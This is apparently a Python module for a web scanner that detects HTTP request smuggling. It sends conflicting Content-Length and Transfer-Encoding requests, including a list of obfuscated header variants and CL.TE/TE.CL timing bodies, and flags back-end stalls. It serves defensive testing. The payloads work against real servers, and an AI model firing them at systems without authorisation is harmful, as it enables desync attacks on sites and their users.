import socket
import ssl
import time
import urllib.parse

from webbuddy.sdk import Finding, Module, Option

CRLF = "\r\n"

# Obfuscated Transfer-Encoding headers that a front-end and back-end may disagree on.
# (name, teline) -- teline is the exact bytes placed on the Transfer-Encoding line.
PERMUTATIONS = [
    ("default",      "Transfer-Encoding: chunked"),
    ("spacejoin",    "Transfer Encoding: chunked"),
    ("underjoin",    "Transfer_Encoding: chunked"),
    ("spacedname",   "Transfer-Encoding : chunked"),
    ("nameprefix",   " Transfer-Encoding: chunked"),
    ("valueprefix",  "Transfer-Encoding:  chunked"),
    ("tabprefix",    "Transfer-Encoding:\tchunked"),
    ("vertprefix",   "Transfer-Encoding:\x0bchunked"),
    ("ffprefix",     "Transfer-Encoding:\xffchunked"),
    ("nbspprefix",   "Transfer-Encoding:\xa0chunked"),
    ("commaCow",     "Transfer-Encoding: chunked, identity"),
    ("dualchunk",    "Transfer-Encoding: chunked" + CRLF + "Transfer-Encoding: identity"),
    ("revdualchunk", "Transfer-Encoding: identity" + CRLF + "Transfer-Encoding: chunked"),
    ("quoted",       'Transfer-Encoding: "chunked"'),
    ("aposed",       "Transfer-Encoding: 'chunked'"),
    ("lazygrep",     "Transfer-Encoding: chunk"),
    ("multiCase",    "TrAnSFer-EnCODinG: cHuNkeD"),
    ("uppercase",    "TRANSFER-ENCODING: CHUNKED"),
    ("nested",       "Transfer-Encoding: cow chunked bar"),
    ("gareth",       "Transfer-Encoding\n : chunked"),
    ("badsetupCR",   "Fooz: bar\rTransfer-Encoding: chunked"),
    ("badsetupLF",   "Fooz: bar\nTransfer-Encoding: chunked"),
    ("tabwrap",      "Transfer-Encoding: \n\tchunked"),
    ("vertwrap",     "Transfer-Encoding: \n\x0bchunked"),
]

# Classic PortSwigger time-differential bodies: a mismatched parser blocks waiting for more bytes
DETECTION = [
    ("CL.TE", 5, CRLF + "1" + CRLF + "Z" + CRLF + "Q" + CRLF + CRLF),
    ("TE.CL", 6, CRLF + "0" + CRLF + CRLF + CRLF + "G"),
]

# Seconds a back-end must stall before we treat a hang as a desync signal
DELAY_THRESHOLD = 5.0
SOCKET_TIMEOUT = 10.0


@Module(dependencies=["http-probe"], severity="high",
        description="Sends conflicting Content-Length/Transfer-Encoding requests and flags time-delay desync",
        options=[Option("target", "Test only this URL instead of the discovered host"),
                Option("method", "HTTP method for the smuggled request (default POST)")])
def RequestSmuggling(target, context):
    Url = target if target.startswith("http") else f"https://{target}"
    if context.scope is not None and not context.scope.IsInScope(Url):
        return []
    Parsed = urllib.parse.urlparse(Url)
    Host = Parsed.hostname or ""
    if not Host:
        return []
    Port = Parsed.port or (443 if Parsed.scheme == "https" else 80)
    Path = Parsed.path or "/"
    Method = (context.Option("method") or "POST").upper()
    UseTls = Parsed.scheme == "https"

    # A well-formed request must come back fast, or timing tells us nothing
    Control = SendRaw(Host, Port, UseTls, BuildControl(Method, Path, Host))
    if Control is None or Control >= DELAY_THRESHOLD:
        return []

    for Name, TeLine in PERMUTATIONS:
        for DetectName, Length, Body in DETECTION:
            Request = BuildSmuggle(Method, Path, Host, TeLine, Length, Body)
            if not TimedOut(Host, Port, UseTls, Request):
                continue
            # Confirm: a one-off hang is often just jitter
            if TimedOut(Host, Port, UseTls, Request):
                Evidence = (f"Request with obfuscated Transfer-Encoding ({Name}) and a {DetectName} body "
                            f"stalled the back-end past {DELAY_THRESHOLD:.0f}s on two attempts, while a normal "
                            f"request returned in {Control:.2f}s. Confirm manually before exploiting -- "
                            f"timing can give false positives.")
                return [Finding(f"HTTP request smuggling (time-delay, {DetectName}/{Name})", Url,
                                severity="high", module="request-smuggling", key=f"{DetectName}:{Name}",
                                evidence=Evidence)]
    return []


def BuildControl(method: str, path: str, host: str) -> bytes:
    Lines = [f"{method} {path} HTTP/1.1", f"Host: {host}", "Connection: close", "Content-Length: 0", "", ""]
    return CRLF.join(Lines).encode("latin-1", "ignore")


def BuildSmuggle(method: str, path: str, host: str, teLine: str, length: int, body: str) -> bytes:
    Head = (f"{method} {path} HTTP/1.1{CRLF}"
            f"Host: {host}{CRLF}"
            f"Content-Length: {length}{CRLF}"
            f"{teLine}{CRLF}{CRLF}")
    return (Head + body).encode("latin-1", "ignore")


# Returns how long until first response bytes, or None on connection error
def SendRaw(host: str, port: int, useTls: bool, payload: bytes):
    Start = time.time()
    try:
        Raw = socket.create_connection((host, port), timeout=SOCKET_TIMEOUT)
        Connection = Wrap(Raw, host) if useTls else Raw
        try:
            Connection.settimeout(SOCKET_TIMEOUT)
            Connection.sendall(payload)
            Connection.recv(16)
            return time.time() - Start
        finally:
            Connection.close()
    except socket.timeout:
        return time.time() - Start
    except Exception:
        return None


def TimedOut(host: str, port: int, useTls: bool, payload: bytes) -> bool:
    Elapsed = SendRaw(host, port, useTls, payload)
    return Elapsed is not None and Elapsed >= DELAY_THRESHOLD


def Wrap(raw, host: str):
    Context = ssl.create_default_context()
    Context.check_hostname = False
    Context.verify_mode = ssl.CERT_NONE
    return Context.wrap_socket(raw, server_hostname=host)
